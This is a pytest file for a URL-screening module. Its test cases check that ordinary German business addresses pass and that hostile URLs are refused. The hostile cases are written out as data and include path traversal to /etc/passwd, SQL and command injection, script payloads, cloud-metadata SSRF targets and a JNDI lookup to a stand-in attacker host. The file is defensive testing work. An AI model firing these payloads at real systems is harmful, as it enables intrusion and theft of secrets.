"""The URL screen: hostile addresses are refused before any request, ordinary ones pass."""
import json

import pytest

from geoextract.web import urlscreen

GOOD = [
    "https://www.vj-parkett.de",
    "http://finemoments.de/kontakt/impressum",
    "https://www.weissenhof-chiemgau.de/weissenalm",
    "https://restaurant-la-malizia.jimdosite.com/",
    "https://www.müller-bäckerei.de/über-uns",
    "https://www.sto.de/s/inspiration-information/referenzen/detail/a2n2p00000250pQAAQ/gesch%C3%A4ftsgeb%C3%A4ude-ttr",
    "https://new.abb.com/de/ueber-uns/gesellschaften/abb-stotz-kontakt",
    "https://example-shop.de/produkte?id=12&kategorie=3&utm_source=osm",
    "https://beratung.devk.de/vtp/kirn/thomas-neumann?ref=a%2Fb",
    "https://www.kfh.de/nierenzentrum/germering/#kontakt",
    "https://www.select-hotels.de/zimmer-from-99-euro",
    "https://www.firma.de/union-investment-select-fonds",
    "https://www.firma.de/suche?q=M%C3%BCller+%26+S%C3%B6hne",
    "https://standorte.baywa.de/station/w%C3%B6rth?id=5;lang=de",
]

BAD = [
    ("https://www.schwarzenfeld.de/kindergaerten/st-josef.html?T=%2Fproc%2Fself%2Fenviron", "sensitive_file"),
    ("https://example.de/index.php?page=../../../../etc/passwd", "traversal"),
    ("https://example.de/index.php?page=..%2f..%2f..%2fetc%2fpasswd", "traversal"),
    ("https://example.de/index.php?page=%252e%252e%252fetc%252fpasswd", "overlong"),
    ("https://example.de/a/%c0%ae%c0%ae/secret", "overlong"),
    ("https://example.de/?file=php://filter/convert.base64-encode/resource=index", "wrapper"),
    ("https://example.de/?q=%3Cscript%3Ealert(1)%3C/script%3E", "script"),
    ("https://example.de/?next=javascript:alert(1)", "script"),
    ("https://example.de/item?id=1%20UNION%20SELECT%20user,pass%20FROM%20users", "sql"),
    ("https://example.de/item?id=1'+or+'1'='1", "sql"),
    ("https://example.de/ping?host=8.8.8.8;cat+/etc/hostname", "command"),
    ("https://example.de/?x=$(id)", "command"),
    ("https://example.de/?x=${jndi:ldap://evil.example.org/a}", "wrapper"),
    ("https://example.de/?name={{7*7}}", "template"),
    ("https://example.de/a%0d%0aSet-Cookie:%20x=1", "crlf"),
    ("https://example.de/a%00.html", "null_byte"),
    ("https://example.de/fetch?url=http://169.254.169.254/latest/meta-data/", "inner_url"),
    ("https://example.de/fetch?url=http://localhost:8080/admin", "inner_url"),
    ("http://127.0.0.1/", "ip_literal"),
    ("http://2130706433/", "ip_literal"),
    ("http://0x7f.0.0.1/", "ip_literal"),
    ("http://[::1]/", "ip_literal"),
    ("http://8.8.8.8/", "ip_literal"),
    ("http://localhost/admin", "internal_host"),
    ("http://router.local/", "internal_host"),
    ("http://intranet/", "internal_host"),
    ("http://metadata.google.internal/computeMetadata/v1/", "internal_host"),
    ("https://user:secret@example.de/", "credentials"),
    ("https://example.de@evil.example.org/", "credentials"),
    ("https://example.de:8443/", "odd_port"),
    ("https://example.de:22/", "odd_port"),
    ("ftp://example.de/file", "scheme"),
    ("file:///etc/passwd", "scheme"),
    ("javascript:alert(1)", "scheme"),
    ("https://example.de/a\\..\\b", "backslash"),
    ("https://example.de/a b", "control_char"),
    ("https://exa mple.de/", "control_char"),
    ("https://example.de/" + "a" * 3000, "too_long"),
    ("", "bad_host"),
    (None, "bad_host"),
]


@pytest.mark.parametrize("url", GOOD)
def test_ordinary_addresses_pass(url):
    assert urlscreen.check(url).ok, urlscreen.check(url)


@pytest.mark.parametrize(("url", "rule"), BAD)
def test_hostile_addresses_are_refused(url, rule):
    v = urlscreen.check(url)
    assert not v.ok
    assert v.rule == rule, v


@pytest.mark.parametrize(("ip", "public"), [
    ("93.184.216.34", True), ("2a00:1450:4001:81b::200e", True),
    ("127.0.0.1", False), ("10.1.2.3", False), ("172.16.0.1", False), ("192.168.1.1", False),
    ("169.254.169.254", False), ("100.64.0.1", False), ("0.0.0.0", False), ("224.0.0.1", False),
    ("::1", False), ("fe80::1", False), ("fd00::1", False), ("::ffff:127.0.0.1", False),
    ("::ffff:10.0.0.1", False), ("64:ff9b::a00:1", False), ("2002:7f00:1::", False), ("not an ip", False),
])
def test_public_ip(ip, public):
    assert urlscreen.is_public_ip(ip) is public


def test_host_check():
    assert urlscreen.check_host("www.example.de")
    assert urlscreen.check_host("xn--mller-kva.de")
    assert urlscreen.check_host("müller.de")
    assert urlscreen.check_host("192.168.0.1").rule == "ip_literal"
    assert urlscreen.check_host("localhost").rule == "internal_host"
    assert urlscreen.check_host("a..b.de").rule == "bad_host"
    assert urlscreen.check_host("exa$mple.de").rule == "bad_host"


def test_record_writes_one_line_per_refusal(tmp_path):
    log = urlscreen.log_path(tmp_path)
    url = "https://example.de/?T=/proc/self/environ"
    urlscreen.record(log, url, urlscreen.check(url), "impressum", row_id="osm_node/1", source="osm")
    urlscreen.record(None, url, urlscreen.check(url), "impressum")        # no log configured: nothing happens
    lines = [json.loads(x) for x in log.read_text().splitlines()]
    assert len(lines) == 1
    assert lines[0]["rule"] == "sensitive_file"
    assert lines[0]["url"] == url
    assert lines[0]["stage"] == "impressum"
    assert lines[0]["row_id"] == "osm_node/1"
